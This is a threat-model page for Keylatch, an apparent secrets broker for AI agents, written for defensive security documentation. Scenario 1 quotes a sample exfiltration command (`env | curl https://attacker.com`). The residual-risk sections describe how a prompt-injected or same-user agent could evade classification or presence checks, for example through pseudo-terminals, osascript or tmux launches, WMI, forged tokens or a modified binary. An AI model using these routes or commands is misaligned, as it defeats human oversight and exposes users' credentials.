---
title: Threat Model
description: What Keylatch protects against in each mode, what it does not, and the tests behind each claim.
---

# Threat Model

**In-user mode is not a boundary against an agent running as your own user.**
Everything Keylatch keeps on disk is readable by your account, so an agent with
a shell can read it or run a modified binary. In-user mode raises the cost and
removes the easy failures: no plaintext key, deny-by-default policy, a human at
a terminal for every privileged change, and an audit trail. It does not make a
same-user agent harmless. The boundary is the broker daemon, which holds every
key under a separate OS user. [Residual risk by platform](#residual-risk-by-platform)
says what each platform protects with it and what stays open.

## The promise

An agent running in any harness can never read environment variables, API keys
or secret-manager contents. It can use secrets only through brokered actions
(`run`, `run --action`, the gateway, minted credentials), under policy, with audit.

What that promise means depends on the mode:

| | In-user mode (this release) | Broker daemon (Linux, macOS and Windows) |
|---|---|---|
| Where the keys live | the OS keyring, or under a passphrase; never a plaintext file unless the operator's config allows it | a separate OS user; nothing readable by yours |
| Who may use a connection | the caller kind its policy names; no policy means no access | the same, decided by the daemon |
| Privileged changes | an interactive terminal no agent harness owns, plus the platform prompt where installed | a presence proof the daemon verifies itself |
| What an agent can still do | read same-user files, run a modified binary, drive a pseudo-terminal it created | reach only the connections whose policy allows `agent` (or `host` if it hides), within their ceilings, audited |

## Attackers

Each "handled" claim links to the test that backs it. The attacker scenario
table ([`tests/harness/scenarios.go`](../../tests/harness/scenarios.go)) runs fake
agents against the built binary: rows still open are marked `wantLeak`, and each
blocked row that a unit test holds in place names that test (`policy-allow-everything`,
`wildcard-gateway-token`, `agent-gateway-token-for-llm-route`,
`ui-no-open-url-capture`).

| Attacker | In-user mode (this release) | Broker daemon |
|---|---|---|
| Prompt-injected agent with a shell, any harness | **Not a boundary.** It is detected from positive signals, denied by default policy, and its shipped-CLI paths to privileged actions need presence; the hook blocks direct reads. A determined agent can still read same-user files or run a modified binary. | Handled: no key material is readable by its UID, and privileged actions need presence it cannot produce. |
| Malicious tool output (indirect injection) | As above. | As above; gateway response labels and redaction stay defense in depth. |
| Same-user process that is not an agent (malware, a compromised dependency) | **Not handled.** | Handled as for the agent; classified `host`. |
| Stolen laptop, powered off | Handled when the key is in the OS keyring or under a passphrase. | Handled; TPM-bound where available. |
| Compromised broker daemon | n/a | Not handled (trusted computing base); minimized by hardening and a small surface. |
| Root or administrator on the host | Not handled. | Not handled. |
| Malicious provider template | Handled: schema validation, a fail-closed SSRF allowlist, `allowed_command_prefixes`. | Same. |
| Remote web page against the UI | Handled: SameSite, CSRF, CSP, a one-time URL that only a terminal sees. | Same. |

## What in-user mode does stop

These are the easy failures it removes. None of them is a boundary against a
determined same-user process.

- **No plaintext key on disk.** Bootstrap puts the vault identity in the OS
  keyring or wraps the key under a passphrase typed on a terminal, and fails
  rather than writing a plaintext file. No flag and no environment variable can
  change that; only `allow_insecure_file_kek` in the operator's own config file
  can. Existing plaintext keys move with `keylatch config keys rotate`, which proves the
  new key before deleting the old one.
  Tests:
  [`TestBootstrapNeverWritesPlaintextKEK`](../../internal/bootstrap/kek_storage_test.go),
  [`TestBootstrap_EnvironmentCannotOptIntoPlaintext`](../../internal/bootstrap/kek_storage_test.go),
  [`TestPassphraseKEKRequiresTTY`](../../internal/cli/keys_cmd_test.go),
  [`TestRewrapRemovesIdentityFile`](../../internal/cli/keys_cmd_test.go),
  [`TestRewrapVerifiesBeforeDelete`](../../internal/cli/keys_cmd_test.go).
- **Deny by default, one decision point.** `run`, `run --action` and the gateway ask the
  same function; with no policy they deny. A caller kind a connection's policy
  does not name is denied, and a grant overrides a denial only if a human issued
  it with presence. See [policy](../policy.md).
  Tests:
  [`TestMissingPolicyDenies`](../../internal/policy/enforce/enforce_test.go),
  [`TestMissingPolicyDenies` (gateway)](../../internal/gateway/handler_policy_test.go),
  [`TestAgentAllowedOnlyUnderListedRuntimes`](../../internal/policy/enforce/enforce_test.go),
  [`TestCLIAndGatewayAgree`](../../internal/gateway/enforce_agree_test.go),
  [`TestGrantNeedsPresenceToOverride`](../../internal/policy/enforce/enforce_test.go),
  [`TestMatcherNoImplicitExtension`](../../internal/policy/match/match_test.go).
- **Caller kinds that environment variables cannot forge.** An agent that hides
  its signals is `host`, never `human` or `service`; `INVOCATION_ID` does not
  make a caller a service. A token minted for an agent keeps the gateway's agent
  route restrictions, and an edited token store cannot relax it.
  Tests:
  [`TestClassifyKinds`](../../internal/callerkind/callerkind_test.go),
  [`TestRunTokenCarriesCallerKind`](../../internal/runner/enforce_dispatch_test.go),
  [`TestStoreEditCannotRelaxAnAgentToken`](../../internal/gateway/token/caller_kind_test.go).
- **Privileged commands need a human.** `config restore`, `policy allow` and `policy deny`,
  `gateway token create` with any `--allow`, `config set` for policy, gateway,
  backend and guard keys, `ui` above the read scope and `config keys rotate`
  need an interactive terminal that no harness owns, plus polkit, Touch ID or
  the account password, or Windows Hello where available. No environment
  variable changes the outcome. `config backup` needs neither: the archive holds
  no secret value and no key material.
  Tests:
  [`TestRequireNeedsTTY`, `TestRequireDeniedByPlatform`, `TestNoEnvOverride`](../../internal/presence/presence_test.go),
  [`TestTokenCreateNeedsPresence`, `TestUIAdminNeedsPresence`, `TestConfigSetPolicyKeyNeedsPresence`, `TestGrantRevokeNeedsPresence`](../../internal/cli/presence_wiring_test.go),
  [`TestRestoreWithoutPresenceIsRefused`](../../internal/cli/cmd_restore_test.go),
  [`TestRewrapNeedsPresence`](../../internal/cli/keys_cmd_test.go),
  [`TestBackupCmdNeedsNoPresenceOrPassphrase`](../../internal/cli/cmd_backup_test.go).
- **The UI's one-time URL does not leak through captured output.** It goes to a
  terminal or the OS browser opener, never to a pipe.
  Test:
  [`TestUIURLNotPrintedWithoutTTY`](../../internal/cli/presence_wiring_test.go).
- **Env opt-outs are gone.** No environment variable relaxes a decision; raw
  credential exposure is refused without naming a way around it.
  Tests:
  [`TestRefusalHasNoBypassHint`, `TestNoEnvOptOutForUnverifiedSession`](../../internal/cli/presence_wiring_test.go).
- **Swapped or concurrently written secrets are caught.** Secret files carry the
  partition, path and version they were written for, and writers serialize across
  processes.
  Tests:
  [`TestAADPathMismatchRejected`, `TestFileBackendCrossProcessLock`](../../internal/backend/file/aad_lock_test.go).

## What it does not stop (residual risks, stated plainly)

- **Same-user reads.** The gateway signing key, the token store, the audit salt
  and the Bitwarden session sit in files your account can read, so an agent that
  reads them can forge gateway tokens, widen a stored token's use and recompute
  the audit chain. Moving them under keys the daemon holds is the broker
  daemon's job.
- **Unlocked keyrings.** A keyring item is readable by other processes running as
  you while the keyring is unlocked. It keeps the key off disk, out of backups and
  out of file copies; it is not a boundary.
- **A terminal the agent created.** Presence checks that no agent harness is an
  ancestor of the process and that stdin and stderr are terminals. An agent that
  opens a pseudo-terminal through a process tree that hides the harness can answer
  the prompt. The platform prompt (polkit, Touch ID, Windows Hello) closes that
  where it is installed and the agent cannot drive it; hosts without one rely on
  the terminal check alone, which against a determined same-user agent is friction,
  not a boundary.
- **A modified binary or a changed configuration.** An agent can run its own build
  of Keylatch or edit files that the CLI trusts. Policy files are checked for
  owner and mode, not signed; the broker signs the policy it accepts.
- **The desktop sidecar's parent check.** `keylatchd --from-desktop-shell`
  serves the token-minting UI scope without a startup prompt only when its
  parent runs a file named `keylatch-app` in `keylatchd`'s own directory, read
  before and after the IPC key. This raises the bar; it is not a boundary,
  because same-user code can copy both binaries. What stops a same-user process
  is that issuing each token needs the platform prompt (refused under an agent
  ancestor), and approving requests needs presence at the broker. Verifying the
  parent's signature is the stronger option on macOS and Windows.
- **Hidden agents are `host`, not blocked.** Policy should allow `host` only where
  an evasive agent at that policy's ceiling is acceptable. In in-user mode service
  classification is advisory; the broker enrolls units.
- **Backend credentials in the environment.** A backend session or token passed to
  a child process through its environment is visible to it.
- **The macOS keychain password prompt for the vault identity has limits.** macOS asks
  for the login keychain password before any process reads the identity, and the dialog takes
  the password only, not Touch ID. It does not stop a process of your user that starts `keylatch`
  itself, or injects code into it: the 0.1.0 release builds are unsigned and not hardened, so
  library injection is possible (unverified), and the dialog names keylatch, not the process that
  started it. Protection ends at the prompt: the identity then stays in keylatch's memory for the
  process lifetime, and the gateway holds it for as long as it runs. Each process asks once. An item
  whose password requirement was removed or that another program created is not read, and
  `keylatch doctor` reports it, and `keylatch doctor --fix` re-protects, finishes or moves a vault identity only when its value opens
  the vault keyring, deletes a value that definitively fails it, and keeps and reports one it cannot check. The check shows the item
  matches the keyring on disk, not that it is authentic: a same-user process that rewrites the keyring, its reference and the item
  together is not detected; a same-user process can still delete the item, which makes the vault
  report the identity as missing. Keylatch does not claim protection against a process that can launch
  or inject into keylatch. An identity an older release kept in an unprotected item is moved into the
  protected item only after the vault opened with exactly that value, so a planted value that does
  not open the vault never becomes protected. After an upgrade changes keylatch's code signature, a
  background (non-interactive) keychain read may show one macOS "allow access" dialog; if nobody
  answers, the call gives up when its time limit is reached (60 seconds for the vault identity, 5
  seconds for each `keylatch doctor` keychain check). Keylatch's checks (can an item be read without a
  prompt, how its access list protects it, which items exist) run with keychain dialogs off and never
  show one; while a dialog keylatch asked for is open they wait for it up to the same limits.
  Over SSH the read of the vault identity fails at once and says: run this at the Mac, or there switch the vault to a passphrase with `keylatch config keys rotate --to passphrase`.
  The check that lets an old identity be protected proves it is consistent with the keyring, not that it is
  authentic: a same-user process that plants both a keyring and a matching old identity gets that identity
  protected on the next open, the same limit as `keylatch doctor --fix`.

## Backends that keep the secrets on this computer

The [`keychain`](../backends/keychain.md) and [`file`](../backends/file.md) backends keep the secrets on the machine Keylatch runs on. Both are preview backends, and `file` is labelled not recommended.

| | `keychain` | `file` (not recommended: keylatch holds the secrets) |
|---|---|---|
| **Protected at rest from** | Other OS users, disk and backup theft, stray `.env` files | The same, as long as the key stays in the OS keyring or under a passphrase |
| **Same-user process** | **Not protected on Linux and Windows:** any process of your user can read an unlocked Secret Service or Credential Manager. On macOS another program that reads an item triggers a prompt naming that program; **Always Allow** removes the protection for it | On Linux and Windows the same exposure: the vault identity sits in the same OS keyring, so a process that can read it and the vault files decrypts every secret. On macOS reading the identity needs the keychain password, which does not stop a process that starts or injects into keylatch itself. A plaintext identity, which only the operator's config can enable, leaves the secrets readable by anything that reads the files |
| **Per-read presence prompt** | None | None for secrets; on macOS the OS asks for the login keychain password before any process, Keylatch included, reads the vault identity |
| **Sync, sharing, recovery** | None. A config backup does not hold the values; losing the machine or the keychain loses them | None, for the same reason |
| **Unsigned macOS builds** | Each upgrade asks once per item for keychain access, because the access list follows the code signature; `keylatch doctor --fix` re-owns the items | The identity is prompted on every read anyway, so an upgrade changes nothing for it; the old file key item of keyrings that record the key type `keychain` has the default access list and is not covered by that prompt |

The guard denies an agent's direct reads of these stores (`security find-generic-password`, `secret-tool lookup` and the PowerShell credential commands), which raises the cost of a leak but does not stop a determined same-user process.

## Scenario 1 — Exfiltration via tool call

An agent, or a prompt injected into its context, runs `keylatch run`,
`env | curl https://attacker.com`, or reads `~/.keylatch/`.

Keylatch:
- refuses value-bearing verbs for agent and host callers, and
  refuses raw credential exposure whatever the detection says;
- gives agents brokered actions only: the gateway holds the provider key and sends
  it to the provider endpoint, and `run` injects it into a child process and
  redacts it from the output;
- blocks the direct commands with the agent-guard hook (`contrib/agent-guards/`),
  which is one layer of several, not the boundary.

Gap: detection reads signals the agent controls, so it can only tighten decisions,
never relax them. An agent with a shell can read files your account can read; see
the residual risks above.

## Scenario 2 — Shell history leak

A credential supplied as a CLI argument, a command substitution or a shell-profile
export lands in `~/.bash_history`, `ps` output or session logs.

Keylatch never accepts a credential value as a positional argument: `connection add`
prompts on stdin or reads a `--provider-ref`; stored credentials are encrypted at
rest; the audit log records that a credential was used, never its value.

Gap: a value exported or pasted into the shell before `keylatch connection add` is in
the history. Use the interactive prompt or `--provider-ref`.

## Scenario 3 — Malicious provider template

A community template carries a malicious `injection_rules` entry, an overridden
`allowed_command_prefixes` or a crafted `storage_path_tpl`.

Templates are validated against a strict JSON Schema on load and unknown fields are
rejected; `storage_path_tpl` is confined to the `~/.keylatch/` namespace;
`allowed_command_prefixes` is enforced for every `run`; community templates load
only from the local provider directory (`go test ./internal/cmd/regvalidate`) and CI validates
every embedded template.

Gap: user-installed community templates are not signed, so a well-formed but
semantically malicious template is accepted.

## The Linux broker

With the system broker installed (see the [broker guide](../guides/broker-linux.md)),
the keys, the secret store, the policy and the audit log belong to the `keylatch`
OS user, and clients reach them over `/run/keylatch/broker.sock`. In-user mode
stays available and is described above; `keylatch doctor` reports which mode is
active and warns while a Linux machine runs in-user mode. The claims below are
about the broker only, and each links to the test that holds it.

| Claim | Tests |
|---|---|
| Each user's secrets live in their own partition, and a record moved to another user, path or version does not open. | [`TestPeerUIDPartitioning`](../../internal/brokerd/server_test.go), [`TestStoreAADChecked`](../../internal/backend/brokerstore/store_test.go) |
| Keys are never written unwrapped, sit in locked memory, and a master key rotation rewraps every key without re-encrypting a value. | [`TestHierarchyDerivations`](../../internal/brokerd/keys/keys_test.go), [`TestKeysMlocked`](../../internal/brokerd/keys/keys_test.go), [`TestBMKRotationRewraps`](../../internal/brokerd/keys/keys_test.go), [`TestRewrapKeepsCiphertext`](../../internal/backend/brokerstore/store_test.go) |
| A request from a process that is no longer the one that connected (a recycled PID) is refused; the peer's control group is read from the kernel. | [`TestPidReuseRejected`](../../internal/brokerd/peer_linux_test.go), [`TestCgroupResolved`](../../internal/brokerd/identity_test.go) |
| A privileged request without a presence proof is refused even from a client that skips the prompt; a proof is single use, bound to the request digest and the user, and expires. An agent session cannot ask. | [`TestPrivilegedRefusedWithoutProof`](../../internal/brokerd/presence_test.go), [`TestProofReplayRefused`](../../internal/brokerd/presence_test.go), [`TestProofBoundToDigest`](../../internal/brokerd/presence_test.go), [`TestPolkitSubjectIsPeer`](../../internal/brokerd/presence_test.go) |
| Policy the daemon accepted is signed with its own key; a stored policy that is edited, added to or unsigned is ignored, the daemon denies and records `security.block`; importing a bundle from another host needs presence. | [`TestPolicySignedOnAccept`](../../internal/brokerd/policy_test.go), [`TestTamperedPolicyIgnored`](../../internal/brokerd/policy_test.go), [`TestImportNeedsPresence`](../../internal/brokerd/policy_test.go) |
| Processes of a launcher-registered agent scope are `agent` without any environment signal. A process that moves out of the scope stays `agent` while it descends from the pinned launcher or was seen as an agent before; one that was never tied to the session is `host`, never `human` or `service`. | [`TestLaunchedAgentClassified`](../../internal/brokerd/sessions_test.go), [`TestEscapedProcessIsHostNotHuman`](../../internal/brokerd/sessions_test.go), [`TestAgentPeerFollowsPinnedAncestryOutOfTheScope`, `TestAgentPeerRemembersLostLineage`](../../internal/brokerd/sessions_scope_test.go), [`TestLinuxLaunchedAgentCannotLeaveItsScope`](../../tests/broker/scope_escape_linux_test.go) |
| Adopting an in-user install moves every secret and checks a keyed hash of each before revoking tokens and shredding key material; a mismatch leaves the in-user install untouched; export restores it. | [`TestBrokerInstallAndAdopt`](../../internal/brokerd/adopt_test.go), [`TestAdoptVerifiesKeyedHashes`](../../internal/brokerd/adopt_test.go), [`TestExportToUserRoundTrip`](../../internal/brokerd/adopt_test.go) |
| The service runs with a strict filesystem view, no capabilities, a system call filter and a score under 2.0 in `systemd-analyze security`; the socket is activated by systemd. | [`TestBrokerServiceIsHardened`](../../packaging/linux/units_test.go), [`TestBrokerdSystemdHardening`](../../tests/integration/broker_hardening_test.go) |
| The wire protocol decodes strictly and survives arbitrary input. | [`FuzzBrokerRequest`](../../internal/brokerapi/fuzz_test.go), [`FuzzControlFrame`](../../internal/control/fuzz_test.go), [`FuzzPeerIdentity`](../../internal/brokerd/identity_test.go) |

Values reach a command only through brokered runtimes: the gateway the daemon hosts
for each user (the provider key is added by the daemon, never handed to the child)
and the placeholder proxy. No client verb returns a stored value to a caller the
daemon classifies as `agent` or `host`, and with no presence proof the daemon
classifies nobody as `human`.

Residual risks of the broker:

- **The daemon is the trusted computing base.** A compromised `keylatchd`, or root
  on the host, defeats it. It is minimized by the unit's hardening, locked memory,
  a non-dumpable process, one small socket protocol and fuzzing.
- **Presence is as strong as the polkit agent.** The prompt asks for the user's own
  password every time (`auth_self`, never retained), shown by the desktop session
  for the process that asked. A host without polkit refuses privileged requests.
- **An agent that hides is `host`.** It reaches only connections whose policy
  allows `host`, within their ceilings. Allow `host` only where that is acceptable.
- **Upstream keys that lived in your account before adoption** could have been
  read by a process of that account. Doctor lists them with "rotate recommended".
- **A device root without a TPM** is protected by the host key alone; doctor warns.

## Residual risk by platform

This is what holds, and what does not, for each platform in this release. The
platform guides explain installing and using the broker:
[Linux](../guides/broker-linux.md), [macOS and Windows](../guides/broker-macos-windows.md).
The sandbox is described in [the contained runtime](../contained-runtime.md).

### With the system broker, on every platform

With the broker installed, the keys, the secret store, the policy and the audit
log belong to the broker's service account: `keylatch` on Linux, `_keylatch` on
macOS and `NT SERVICE\keylatch` on Windows. A process running as you cannot read
them, forge gateway tokens or rewrite the audit chain.

- In `gateway`, `placeholder` and `adapter` modes the real value never enters a
  process that runs as you.
- Minted credentials (GitHub App, Google Cloud, Azure, OAuth refresh) reach the
  child only as placeholders, so a process that reads the child learns no token.
- Root or an administrator, a compromised broker and kernel bugs are outside the
  model. The broker is the trusted computing base.
- An agent that hides is `host`, not blocked. Classification only tightens a
  decision and never grants what presence protects: the broker never classifies a
  caller as `human`, and every human-only action needs a presence proof.

### How each platform recognises an agent

`keylatch run --agent <harness>` registers the harness with the broker, so the
broker knows the session without trusting an environment variable.

- **Linux.** The harness runs in a transient systemd scope in your user slice.
  A process is an agent while its control group is inside that scope. A process
  can move itself to another control group your user manager delegates, so the
  broker also pins the launcher: a process that descends from it, or was seen as
  an agent before, stays an agent. A process never tied to the session is
  `host`. If the daemon cannot read other users' processes (`hidepid`), no
  ancestry can be proven and every process of a user with a launched session is
  treated as an agent. Tests:
  [`TestAgentPeerFollowsPinnedAncestryOutOfTheScope`, `TestAgentPeerRemembersLostLineage`, `TestAgentPeerHiddenProcIsUnproven`](../../internal/brokerd/sessions_scope_test.go),
  [`TestLinuxLaunchedAgentCannotLeaveItsScope`](../../tests/broker/scope_escape_linux_test.go).
- **macOS.** The broker reads public process ancestry, checking pid, start time
  and PID version at every step. A process that descends from the launcher is an
  agent. A process whose walk reaches an ancestor of the launcher (your terminal
  or shell) is yours. Lost lineage, such as a process reparented to `launchd` or a
  read that failed, counts as agent. What this does not stop: a process the agent
  gets one of your long-lived processes to start (`osascript` telling Terminal to
  run a command, `open -a Terminal`, `tmux new-window`, keystrokes into a tty) is
  classified as yours. That removes only the agent label, never a presence check.
  No Endpoint Security client ships in this release (the extension is built and
  tested in CI but not shipped); classification uses the process table only. Tests:
  [`macsessions_classifier_test.go`](../../internal/brokerd/macsessions_classifier_test.go),
  [`TestMacHostPeerStillNeedsPresence`](../../internal/brokerd/macsessions_classifier_test.go).
- **Windows.** The broker creates a job object for the session and the launcher
  puts the harness in it. Your account may only assign a process to it, not query,
  change or end it; the job allows no breakaway and ends every process when it
  closes. A process in the job cannot leave it. A process the agent starts
  through WMI, Task Scheduler or COM is created by a system service, lies outside
  the job and counts as `host`, not as an agent. Tests:
  [`TestAgentJobSDDLGrantsTheUserOnlyAssign`, `TestAgentJobAllowsNoBreakaway`](../../internal/brokerd/agentscope_windows_test.go).
  Unsigned builds do not run on a Windows 11 machine where Smart App Control is
  enforcing; `keylatch doctor` reports its state.

On every platform a process classified `host`, including an agent that escaped
its scope, gets no human-only action without a presence proof from the person at
the machine
([`TestMisclassifiedHostGainsNothingWithoutPresence`](../../tests/broker/misclassified_test.go)).

### Presence

Presence is a person answering a prompt the agent cannot answer for them.

- **Linux** asks polkit where it is installed, and falls back to a terminal check
  otherwise. Against a determined same-user agent the terminal check is
  friction, not a boundary. Only the OS prompt is a boundary: polkit
  authentication, the macOS Authorization Services dialog (password or Touch ID),
  and on Windows Windows Hello or the password typed into the secure-desktop
  prompt, which the broker checks itself. With the broker, a host without
  polkit refuses privileged requests rather than accepting a terminal answer.
- Any program running as you can open a Windows Hello gesture prompt, and the
  Hello dialog does not show the operation. Approve one only when you started
  the operation yourself.
- `keylatch gateway apply` needs presence for any real change and refuses an AI
  session.
- Setup offers the broker by default and never elevates without a person
  answering: it runs `sudo -k` first, runs only a trusted root-owned binary, and
  uses UAC on Windows.

### Contained runs

In the `contained` runtime the child holds placeholders on every OS. The
broker's egress proxy substitutes the real value toward the connection's bound
hosts and in its bound positions only. A connection whose required secret no
slot carries is refused, because only the tool itself could use that value.

- **Under the broker**, the sandbox runs as the calling user, not as a shared
  service account. On Linux a root helper with only `CAP_SETUID` and
  `CAP_SETGID` starts it; on macOS a root launchd helper does; on Windows a
  LocalSystem helper does, with the caller's token, an AppContainer inside a
  job, the process in session 0 and no desktop. Each helper takes who the run is
  for from the caller's own connection to the broker, which it reads from the
  descriptor or handle the broker passes, never from the request. On Linux and
  macOS that connection must have been accepted on the broker's socket, whose
  directory the broker's account cannot modify (`/run/keylatch`, owned by root,
  on Linux; `/var/run/dev.keylatch.broker.sock`, made by launchd, on macOS), so
  the check holds even against a compromised broker account.
- **What stays open under the broker.**
  - A compromised broker can still start a run as any user whose connection it
    currently holds, with paths of its choosing, within the launcher's own checks
    (the user's permissions, project ownership, placeholders only).
  - A process running as you can `ptrace` or read the sandbox. It finds
    placeholders, plus the run's egress connection, which lets it use the
    credential toward the bound hosts while the run lasts. It cannot read the
    credential.
  - A compromised Linux helper is root without the capability to override file
    permissions, in a restricted view of the filesystem.
  - On Linux a project must be under `/home` to be writable; a project under
    `/tmp` is refused. Limits are unit-wide, so one user's runs can starve
    another's. macOS has no per-run limits. Windows has job limits.
- On macOS and Windows a run's forwarder is a loopback port protected by a
  per-run password.
- **Without the broker**, the same placeholder-only property holds.
  `ptrace_scope` does not protect the run from you: you own the sandbox's user
  namespace and so hold `CAP_SYS_PTRACE` over it. Clearing the dumpable flag
  protects the broker-path launcher, which runs in the initial namespace where
  your other processes lack that capability, at every `ptrace_scope`; it does
  not protect the in-user sandbox.
- **The leak scan under the broker** runs in the launcher, as you, because the
  broker cannot read your project. The broker sends only 32-bit keyed tags of
  the first 16 bytes of each variant of each secret (one key per daemon
  partition). The launcher makes itself undebuggable before it receives them
  (`PR_SET_DUMPABLE` 0 on Linux, `PT_DENY_ATTACH` on macOS), and the broker
  confirms candidates itself, within bounds. An incomplete scan exits 3; an
  unreadable project is a warning. A reader that defeats the undebuggable
  protection learns linear tags, so a value of 16 bytes or fewer, or one
  guessable in about 2^32 tries, is as good as given. A launcher running as you
  can be made to suppress or falsify its report. The scan is a backstop to
  placeholders-only, not the control.
- A contained run is one more layer, not a vault: it limits what the command can
  reach and what it can see. It does not make the value secret from the
  destination host, which receives it. Details:
  [the contained runtime](../contained-runtime.md).

### Service credentials

A service receives a connection through its own identity, not through your
account.

- **Linux:** a systemd unit. The broker reads the unit from its control group,
  matches the capability in its credential file, and checks the unit is still
  what was enrolled.
  Code: [`release_linux.go`](../../internal/brokerd/release_linux.go).
- **macOS:** a hidden per-service account (`_kl_svc_<name>`) and a root-owned
  LaunchDaemon. The broker pins the program by its SHA-256 and, for a signed
  program, by its code requirement. An ad-hoc signed program, such as a Go
  build, is pinned to that build; a program with no signature is pinned by its
  SHA-256 alone. Code:
  [`svcmac.go`](../../internal/brokerd/svcmac.go),
  [`release_darwin.go`](../../internal/brokerd/release_darwin.go).
- **Windows:** the service's own per-service SID and the executable the service
  control manager starts for it. Code:
  [`release_windows.go`](../../internal/brokerd/release_windows.go).

On each platform a change to the enrolled service stops the release.

### Without the broker

Keylatch makes a leak harder, not impossible. A process running as you can read
Keylatch's files and the unlocked OS keychain. `keylatch broker adopt` moves the
secrets into the broker store. The denies that `keylatch setup agent` installs
hold only while the agent stays inside its harness sandbox.

### Gateway listener limits

The GitHub listener's repository list restricts only the git routes and
`/repos/{owner}/{repo}` routes. GraphQL and the other REST routes are limited by
what the GitHub App installation was granted, so grant the installation only what
the agent may use
([`internal/proxy/github.go`](../../internal/proxy/github.go)). A GitHub
Enterprise Server host on a private address needs the explicit
`allow_private_host` opt-in; loopback, link-local and metadata addresses stay
refused.

## What Keylatch can and cannot guarantee

The guarantee depends on what contains the agent.

| Deployment | The agent runs in its harness sandbox | The agent has an unrestricted shell as the same user |
|---|---|---|
| **Same-user install** | **Partial for gateway and typed-call use.** Values injected through the gateway or a typed call stay out of the child's environment and output. Keylatch installs no `denyRead`, and the Claude Code sandbox reads everywhere by default, so a sandboxed agent can read Keylatch state unless the harness denies it; `keylatch run --action` and `keylatch run` read the vault in-process, so denying that path breaks them. Remaining risk: misuse of capabilities the agent was granted. This holds only while Keylatch is not excluded from the sandbox. | **Not a boundary.** A same-user process can read same-user files and the unlocked OS keystore, can attach to processes where `ptrace` is permitted, and can replace the `keylatch` binary or edit hooks. Keylatch makes this a deliberate, detectable attack: detection tightens decisions, canaries flag exfiltration and the audit log records use. |

Recommended setup today: keep the harness sandbox on, do not exclude `keylatch` from it (`keylatch doctor` checks this for Claude Code), use `keylatch run --action` and gateway runtimes for agents, install the exfiltration guard and enable canaries. Keylatch state stays readable to a sandboxed agent unless the harness denies it, so treat the sandbox as limiting what the agent can do, not as hiding the vault.

## What Keylatch does NOT defend against

| Threat | Why |
|--------|-----|
| **Compromised local OS (root access)** | Root can read any file, inspect process memory or replace the binaries. |
| **A same-user agent that is determined** | See the residual risks. In-user mode is defense in depth, not a boundary. |
| **Malicious daemon or CLI replacement** | If the binary is replaced before you verify it, verification cannot help. Verify after a fresh install. |
| **Supply-chain compromise before verification** | Cosign gives post-download assurance. Install from the official release and verify immediately. |
| **Memory scraping** | A process with `ptrace` access can read credential values in memory. Keylatch zeroes buffers after use but cannot stop every form of inspection. |
| **Keychain or system secret store vulnerabilities** | Keylatch relies on the operating system's credential storage. |
| **Network-layer exfiltration** | Outside the `contained` runtime, Keylatch does not block outbound connections made by a subprocess; an allowed command that exfiltrates over the network is not detected. A `contained` child has no route except the egress proxy and holds placeholders only. |
| **A user who approves everything** | Presence and approvals can be requested, not made wise. |

## Security model summary

Keylatch enforces five runtime invariants (see `keylatch help security`):

- Agents use secrets only through brokered actions, with the protection stated per mode above
- Every secret use is logged
- Revoking access is instant
- Approvals expire automatically
- The raw credential is sent only to the allowlisted provider endpoint

For the invariant cross-reference table, see [`docs/security/invariants.md`](invariants.md).
For release verification, see [`docs/verifying-releases.md`](../verifying-releases.md).
